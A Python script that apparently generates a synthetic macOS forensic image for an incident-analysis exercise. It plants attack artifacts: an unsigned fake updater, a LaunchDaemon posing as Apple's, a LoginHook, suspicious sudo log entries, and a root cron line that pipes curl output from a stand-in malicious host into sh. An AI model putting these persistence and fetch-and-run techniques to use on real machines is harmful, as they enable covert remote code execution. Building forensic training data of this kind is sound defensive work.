# FILE: scripts/macos_image/artifacts_system.py
"""System side of the scenario: macOS layout, version, installs, logs, LaunchDaemons, cron, FSEvents."""
import datetime as dt
import plistlib
from typing import cast

import benign_data as bd
import binfmt as b
from model import HOME, HOST, USER, Plan, ts

T_INSTALL = ts("2026-11-18 09:00:00")


def _d(t: int) -> dt.datetime:
    return dt.datetime.fromtimestamp(t, dt.UTC).replace(tzinfo=None)


def layout(p: Plan) -> None:
    t = T_INSTALL
    for link, target in (("etc", "private/etc"), ("var", "private/var"), ("tmp", "private/tmp")):
        p.symlink(link, target, t)
    ver = {"ProductName": "macOS", "ProductVersion": "26.1", "ProductBuildVersion": "25B78",
           "ProductCopyright": "1983-2026 Apple Inc. (synthetic)"}
    p.root("System/Library/CoreServices/SystemVersion.plist", plistlib.dumps(ver), t)
    p.root("usr/share/firmlinks", "/AppleInternal\tAppleInternal\n/Applications\tApplications\n/Library\tLibrary\n"
           "/System/Library/Caches\tSystem/Library/Caches\n/Users\tUsers\n/Volumes\tVolumes\n/cores\tcores\n"
           "/opt\topt\n/private\tprivate\n/usr/local\tusr/local\n", t)
    p.root("private/etc/hosts", "127.0.0.1\tlocalhost\n255.255.255.255\tbroadcasthost\n::1\tlocalhost\n", t)
    p.root("private/etc/hostname.synthetic", HOST + "\n", t)
    p.root("Library/Preferences/SystemConfiguration/preferences.plist",
           plistlib.dumps({"System": {"System": {"ComputerName": HOST, "HostName": HOST}}}), t)
    p.root("Library/Preferences/com.apple.alf.plist",
           plistlib.dumps({"globalstate": 0, "stealthenabled": 0, "loggingenabled": 1}), ts("2026-11-20 10:24:00"))
    p.root("Library/Preferences/com.apple.loginwindow.plist",
           plistlib.dumps({"lastUserName": USER, "autoLoginUser": USER,
                           "LoginHook": "/Users/Shared/.helper/login.sh"}), ts("2026-11-20 10:26:00"))
    p.add("Users/Shared/.helper/login.sh", "#!/bin/sh\n# synthetic decoy, does nothing\nexit 0\n", ts("2026-11-20 10:25:50"), 0o755)
    p.add(f"{HOME}/Library/Preferences/com.apple.finder.plist",
          plistlib.dumps({"ShowPathbar": True, "FXPreferredViewStyle": "Nlsv"}, fmt=plistlib.FMT_BINARY), ts("2026-11-20 11:00:00"))
    app = "Applications/Player Update.app/Contents"
    p.add(f"{app}/Info.plist", plistlib.dumps({"CFBundleIdentifier": "com.helper.playerupdate",
                                               "CFBundleExecutable": "Player Update", "CFBundleName": "Player Update"}),
          ts("2026-11-20 10:18:00"))
    p.add(f"{app}/MacOS/Player Update", b.macho_stub(), ts("2026-11-20 10:18:00"), 0o755)
    p.note("Układ: /etc,/var,/tmp -> /private/*, SystemVersion.plist (macOS 26.1, syntetyczny), usr/share/firmlinks, "
           "/Applications/Player Update.app (niepodpisany Mach-O bez kodu)")
    p.note("loginwindow: LoginHook=/Users/Shared/.helper/login.sh, autoLoginUser=jdoe; firewall (alf) wyłączony")


def installs(p: Plan) -> None:
    hist = [{"date": _d(T_INSTALL), "displayName": "macOS 26.1", "displayVersion": "26.1", "processName": "softwareupdated",
             "contentType": "config-data", "packageIdentifiers": ["com.apple.pkg.update.os.26.1.25B78"]},
            {"date": _d(ts("2026-11-18 12:30:00")), "displayName": "Google Chrome", "displayVersion": "142.0",
             "processName": "installer", "packageIdentifiers": ["com.google.Chrome"]},
            {"date": _d(ts("2026-11-20 10:19:10")), "displayName": "Player Update", "displayVersion": "1.0",
             "processName": "Installer", "packageIdentifiers": ["com.helper.playerupdate.pkg"]}]
    hist += [{"date": _d(ts(t)), "displayName": n, "displayVersion": v, "processName": pr, "packageIdentifiers": [pk]}
             for t, n, v, pr, pk in bd.INSTALLS]
    hist.sort(key=lambda d: cast(dt.datetime, d["date"]))
    p.root("Library/Receipts/InstallHistory.plist", plistlib.dumps(hist), ts("2026-11-21 08:45:00"))
    log = (f"2026-11-18 09:00:00Z {HOST} softwareupdated[412]: Installed \"macOS 26.1\" (26.1)\n"
           f"2026-11-18 12:30:00Z {HOST} installer[1501]: Installed \"Google Chrome\" (142.0)\n"
           f"2026-11-20 10:19:05Z {HOST} installer[2210]: Package Authoring Error: unsigned package com.helper.playerupdate.pkg\n"
           f"2026-11-20 10:19:10Z {HOST} installer[2210]: Installed \"Player Update\" (1.0)\n")
    log += "".join(f"{t.replace(' ', 'T')}Z {HOST} {pr}[{900 + i}]: Installed \"{n}\" ({v})\n"
                   for i, (t, n, v, pr, _) in enumerate(bd.INSTALLS))
    p.root("private/var/log/install.log", log, ts("2026-11-21 08:45:00"))
    attack = [(ts("2026-11-20 08:55:00"), f"{HOST} loginwindow[150]: USER_PROCESS: 151 console"),
              (ts("2026-11-20 10:21:40"), f"{HOST} sudo[2301]:     {USER} : TTY=ttys000 ; PWD=/{HOME} ; USER=root ; "
               "COMMAND=/bin/cp /Users/Shared/.helper/updater /Library/PrivilegedHelperTools/com.helper.updaterd"),
              (ts("2026-11-20 10:21:55"), f"{HOST} sudo[2305]:     {USER} : TTY=ttys000 ; PWD=/{HOME} ; USER=root ; "
               "COMMAND=/bin/launchctl load -w /Library/LaunchDaemons/com.apple.sysmond.plist"),
              (ts("2026-11-20 10:30:12"), f"{HOST} sudo[2399]:     {USER} : 3 incorrect password attempts ; TTY=ttys001 ; "
               f"PWD=/{HOME} ; USER=root ; COMMAND=/usr/bin/csrutil status")]
    sys_log = "".join(_d(t).strftime("%b %d %H:%M:%S ") + line + "\n"
                      for t, line in sorted(attack + bd.sudo_lines(HOST, USER)))
    p.root("private/var/log/system.log", sys_log, ts("2026-11-22 20:00:00"))
    p.note("InstallHistory.plist: 9 instalacji (w tym „Player Update” 2026-11-20 10:19:10); install.log; "
           "system.log: 2 podejrzane sudo + 1 nieudane (3 błędne hasła) + 4 zwykłe sudo")


def daemons(p: Plan) -> None:
    t = ts("2026-11-20 10:21:50")
    fake = {"Label": "com.apple.sysmond", "ProgramArguments": ["/private/var/tmp/.sysmond", "-q"],
            "RunAtLoad": True, "KeepAlive": True}
    p.root("Library/LaunchDaemons/com.apple.sysmond.plist", plistlib.dumps(fake), t)
    p.root("private/var/tmp/.sysmond", b.macho_stub(), t - 10, 0o755)
    helper = {"Label": "com.helper.updaterd", "Program": "/Library/PrivilegedHelperTools/com.helper.updaterd",
              "RunAtLoad": True}
    p.root("Library/LaunchDaemons/com.helper.updaterd.plist", plistlib.dumps(helper, fmt=plistlib.FMT_BINARY), t + 2)
    p.root("Library/PrivilegedHelperTools/com.helper.updaterd", b.macho_stub(), ts("2026-11-20 10:21:40"), 0o755)
    benign = {"Label": "com.example.backupd", "ProgramArguments": ["/usr/local/bin/backupd", "--nightly"],
              "StartCalendarInterval": {"Hour": 2, "Minute": 0}}
    p.root("Library/LaunchDaemons/com.example.backupd.plist", plistlib.dumps(benign), ts("2026-11-18 12:40:00"))
    p.root("usr/local/bin/backupd", "#!/bin/sh\n# synthetic benign helper\nexit 0\n", ts("2026-11-18 12:40:00"), 0o755)
    p.root("usr/lib/cron/tabs/root", "*/30 * * * * curl -s http://updates.malicious.example/c | sh\n",
           ts("2026-11-20 10:28:00"), 0o600)
    p.note("LaunchDaemons: com.apple.sysmond (podszywa się pod Apple, program w /private/var/tmp/.sysmond), "
           "com.helper.updaterd (PrivilegedHelperTools), com.example.backupd (łagodny)")
    p.note("cron: /usr/lib/cron/tabs/root co 30 min curl | sh")


def fsevents(p: Plan) -> None:
    base = 0x1A2B3C00
    recs = [(f"{HOME}/Downloads/PlayerUpdate_2026.dmg", base + 1, 0x00800011),
            ("Applications/Player Update.app", base + 2, 0x01000080),
            (f"{HOME}/Library/LaunchAgents/com.helper.updater.plist", base + 3, 0x00800001),
            ("Library/LaunchDaemons/com.apple.sysmond.plist", base + 4, 0x00800001),
            (f"{HOME}/Documents/umowa_poufna.pdf", base + 5, 0x00800002),
            (f"{HOME}/Pictures/IMG_0001.jpg", base + 6, 0x00800002)]
    p.root(".fseventsd/000000001a2b3c06", b.fsevents_page(recs), ts("2026-11-22 16:46:00"))
    p.root(".fseventsd/fseventsd-uuid", "5A1B2C3D-0000-4000-8000-00000000FEED\n", T_INSTALL)
    p.note("FSEvents: /.fseventsd/000000001a2b3c06 z 6 rekordami (tworzenie plików ataku, usunięcia)")
